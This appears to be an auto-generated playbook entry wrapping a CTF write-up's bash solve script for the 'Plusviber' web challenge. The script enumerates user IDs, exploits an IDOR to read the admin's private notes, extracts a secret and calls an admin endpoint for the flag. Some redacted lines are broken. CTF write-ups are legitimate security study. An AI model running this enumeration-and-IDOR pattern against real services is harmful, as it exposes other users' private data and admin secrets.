# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D002765177040AED`
> Repository: AirP0WeR/alfactf2026-writeups
> Original path: plusviber/solve/exploit.sh
> Source: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/plusviber/solve/exploit.sh
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env bash Plusviber — IDOR в /api/users/{uuid}/notes раскрывает админскую заметку с админ-эндпоинтом и секретом. Снимаем замедление — получаем флаг. 1) Регистрируемся (выдаётся JWT HS256, sub=username, exp+1y) 2) GET /api/me — узнаём свой id 3) /api/subscribe принимает любой user_id и возвращает {status:"ok"} /api/subscriptions раскрывает UUID-ы реально существующих пользователей. Перебором ловим username `admin` (в нашем случае id=21).

## Concept

!/usr/bin/env bash Plusviber — IDOR в /api/users/{uuid}/notes раскрывает админскую заметку с админ-эндпоинтом и секретом. Снимаем замедление — получаем флаг. 1) Регистрируемся (выдаётся JWT HS256, sub=username, exp+1y) 2) GET /api/me — узнаём свой id 3) /api/subscribe принимает любой user_id и возвращает {status:"ok"} /api/subscriptions раскрывает UUID-ы реально существующих пользователей. Перебором ловим username `admin` (в нашем случае id=21).

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- web_exploitation
- Python

## Tools

curl, python

## Phases

### analysis: Review the documented script

!/usr/bin/env bash Plusviber — IDOR в /api/users/{uuid}/notes раскрывает админскую заметку с админ-эндпоинтом и секретом. Снимаем замедление — получаем флаг. 1) Регистрируемся (выдаётся JWT HS256, sub=username, exp+1y) 2) GET /api/me — узнаём свой id 3) /api/subscribe принимает любой user_id и возвращает {status:"ok"} /api/subscriptions раскрывает UUID-ы реально существующих пользователей. Перебором ловим username `admin` (в нашем случае id=21).

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```bash
#!/usr/bin/env bash
# Plusviber — IDOR в /api/users/{uuid}/notes раскрывает админскую заметку
# с админ-эндпоинтом и секретом. Снимаем замедление — получаем флаг.
set -euo pipefail

BASE='https://plusviber-gt72ov9c.alfactf.ru'

# 1) Регистрируемся (выдаётся JWT HS256, sub=username, exp+1y)
USER="airpwn$RANDOM$RANDOM"
PASS="vibepass$RANDOM$RANDOM"
TOK=$(curl -s -X POST -H 'Content-Type: application/json' \
  "$BASE/api/register" -d "{\"username\":\"$USER\",\"password\":\"$PASS\"}" \
  | python3 -c 'import json,sys; print(json.load(sys.stdin)["token"])')
H="Authorization: Bearer $TOK"

# 2) GET /api/me — узнаём свой id
ME=$(curl -s -H "$H" "$BASE/api/me")
MY_ID=$(echo "$ME" | python3 -c 'import json,sys; print(json.load(sys.stdin)["id"])')
echo "[+] my id=$MY_ID"

# 3) /api/subscribe принимает любой user_id и возвращает {status:"ok"}
#    /api/subscriptions раскрывает UUID-ы реально существующих пользователей.
#    Перебором ловим username `admin` (в нашем случае id=21).
for i in $(seq 1 250); do
  curl -s -o /dev/null -X POST -H "$H" -H 'Content-Type: application/json' \
    "$BASE/api/subscribe" -d "{\"user_id\":$i}"
done

ADMIN_UUID=$(curl -s -H "$H" "$BASE/api/subscriptions" | \
  python3 -c '
import json,sys
for s in json.load(sys.stdin):
    if s["user"]["username"]=="admin":
        print(s["user"]["uuid"]); break')
echo "[+] admin uuid=$ADMIN_UUID"

# 4) IDOR: /api/users/{uuid}/notes без проверки владельца — читаем чужие заметки
NOTES=$(curl -s -H "$H" "$BASE/api/users/$ADMIN_UUID/notes")
echo "[+] admin notes:"; echo "$NOTES" | python3 -m json.tool

# Достаём секрет из заметки "Настройки замедления"
SECRET=<REDACTED_SECRET> "$NOTES" | python3 -c '
import json,sys,re
for n in json.load(sys.stdin):
    m=re.search(r"secret=<REDACTED_SECRET>", n["content"])
    if m: print(m.group(1)); break')
echo "[+] secret=<REDACTED_SECRET>"

# 5) POST /api/admin/settings/account-slowdown?secret=... снимает замедление,
#    в ответе сервер выдаёт флаг.
RESP=$(curl -s -X POST -H "$H" -H 'Content-Type: application/json' \
  "$BASE/api/admin/settings/account-slowdown?secret=<REDACTED_SECRET>" \
  -d "{\"user_id\":$MY_ID,\"is_slowed\":false}")
echo "[+] $RESP"
echo "$RESP" | grep -oE 'alfa\{[^}]+\}'
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `AirP0WeR/alfactf2026-writeups`
- Path: `plusviber/solve/exploit.sh`
- Commit: `102afb85e54e110ec842c864da9b7dbde45dfe9f`
- URL: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/plusviber/solve/exploit.sh

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
